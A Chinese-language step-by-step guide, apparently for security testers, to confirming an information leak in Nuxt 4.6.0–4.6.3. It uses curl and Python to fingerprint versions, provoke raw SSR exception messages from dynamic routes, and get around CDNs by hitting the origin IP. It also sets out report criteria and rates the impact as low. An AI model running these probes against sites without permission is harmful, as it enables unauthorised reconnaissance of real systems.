# Nuxt 4.6.0–4.6.3 生产 500 错误体匿名回显原始 SSR 异常（CVE-2026-128075）

## 前置条件

- 目标为 Nuxt 4.6.0 – 4.6.3（**4.6.4 修复**）；本例实测 4.6.2。
- 纯匿名：无需账号、Cookie、Token。
- 目标上存在**真实命中的动态路由**（如 `/zh/columns/<slug>`、`/<lang>/news/<id>`），其组件在 setup/render 阶段直接读取可能为 undefined 的对象属性。
- 注意：多 A 记录 / 有 CDN（Cloudflare 等）时，判定一律以「状态码 + 响应体结构」为准，不要只看是否 200。

## 步骤 1 — 版本指纹（决定是否值得继续）

```bash
H='https://<TARGET>'
UA='Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36'

# 拿首页，收集所有运行时 chunk
curl -sk --http2 -A "$UA" "$H/zh/" -o home.html
grep -oE '/[^"'"'"']*\.js' home.html | sort -u > chunks.txt
cat chunks.txt

# 逐个 chunk 找 Nuxt 版本常量（本例路径形如 /_/assets/v2/static/js_DDycfpum.js）
while read -r p; do
  curl -sk --http2 -A "$UA" "$H$p" 2>/dev/null | grep -oE 'get nuxt\(\)\{return`[0-9.]+`\}' && echo "  ^ from $p"
done < chunks.txt
```

期望输出形如：`get nuxt(){return\`4.6.2\`}`。落在 4.6.0–4.6.3 才有下文。

> 4.6.x 的新版资源前缀不一定是 `/_nuxt/`，别只 grep `/_nuxt/`；直接抓全站 `.js` 引用即可。

## 步骤 2 — JSON 分支：一击定性

```bash
curl -sk --http2 -A "$UA" \
  -H 'Accept: application/json' \
  -D json.hdr -o json.body \
  "$H/zh/columns/abc" -w '[%{http_code} %{size_download}B]\n'
cat json.hdr; cat json.body; echo
```

命中判据（实测原文）：

```
HTTP/2 500
content-type: application/json

{"error":true,"url":"https://<TARGET>/zh/columns/abc","statusCode":500,
 "statusMessage":"Server Error",
 "message":"Cannot read properties of undefined (reading 'picture')"}
```

关键点：`message` 是**原始 JS TypeError 文本**，不是「Internal Server Error」这类通用文案；`url` 回显了完整请求地址。字段名（此处 `picture`）直接暴露了组件读取的数据结构。

## 步骤 3 — HTML 分支：证明影响面不止 JSON 客户端

```bash
curl -sk --http2 -A "$UA" \
  -H 'Accept: text/html' \
  -o html.body -w '[%{http_code} %{size_download}B]\n' \
  "$H/zh/columns/abc"

# __NUXT_DATA__ 是扁平 ASCII 载荷数组，直接 grep 异常文本
grep -o 'Cannot read properties[^"]*' html.body | head -3
python3 - <<'PY'
import re, json
h = open('html.body', encoding='utf-8', errors='replace').read()
m = re.search(r'id="__NUXT_DATA__"[^>]*>(.*?)</script>', h, re.S)
arr = json.loads(m.group(1))
# 定位 url/statusCode/statusMessage/message 四元组
for i, v in enumerate(arr):
    if v == 'message':
        print(arr[i+1])
PY
```

实测：HTML 500 / 19455B，`__NUXT_DATA__` 中含
`["url","/zh/columns/abc","statusCode",500,"statusMessage","Server Error","message","Cannot read properties of undefined (reading 'picture')"]`，
且 `data={}`、**无 stack**——这正是「消息级泄露」而非调试模式全开。

## 步骤 4 — 阴性对照（必做，否则容易误判）

```bash
# 多打一层路径 → 走 404 处理，不应出现内部异常文本
curl -sk --http2 -A "$UA" -H 'Accept: application/json' \
  "$H/zh/columns/abc/extra" -w '\n[%{http_code}]\n'
```

实测：`HTTP/2 404`，body 为
`{"error":true,"url":"...","statusCode":404,"statusMessage":"Page not found: /zh/columns/abc/extra"}`，
**只有路径回显、没有异常 message**。对比成立 ⇒ 泄露来自 500 异常处理路径。

## 判据汇总

| 观测 | 结论 |
|---|---|
| 500 + message 为 JS 异常原文（含属性名/参数名） | 命中 CVE-2026-128075 |
| 500 但 message 为通用文案 | 已修复或非该版本 |
| 404 + 仅路径回显 | 路径未进动态路由，换一个真实 slug |
| 200 | 参数未触发报错（loader 有兜底） |

## 失败时的常见原因

1. **Accept 头缺失**：只发 `Accept: */*` 时可能落到 HTML 分支或 CDN 缓存页；两端都要试。
2. **路径不是动态路由**：`/zh/columns/abc/extra` 被 catch-all 吃掉 → 404。先从页面链接/`sitemap.xml` 里取一个真实详情页 URL 再替换参数。
3. **CDN 把 500 换成自定义页**：换 `Accept`、加 `Cache-Control: no-cache` 重试；必要时直连源站 IP（`--resolve`）。
4. **确实已升级到 ≥4.6.4**：此时 message 会被替换成通用文案，属已修复，不要再当发现。
5. **NUXT 页面水合数据开关被关**：JSON 分支命中而 HTML 分支无 `__NUXT_DATA__`，只用 JSON 证据即可。

## 影响边界（写报告时别夸大）

- 仅泄露异常 message（+ url / statusCode / statusMessage），**无 stack、无环境变量、无上游 IP、无凭据、无用户数据**。
- 实际价值：确认框架精确版本与已知漏洞区间、暴露内部字段/参数名，服务后续测绘。定 low。

## 顺带一提的复用姿势

把 `<lang>/columns/<slug>` 换成站上其它动态段（`/news/<id>`、`/tags/<x>`、`/author/<x>`、`/<lang>/<slug>`），逐一试；命中面通常不止一处，但同一根因，报告合并成一条即可。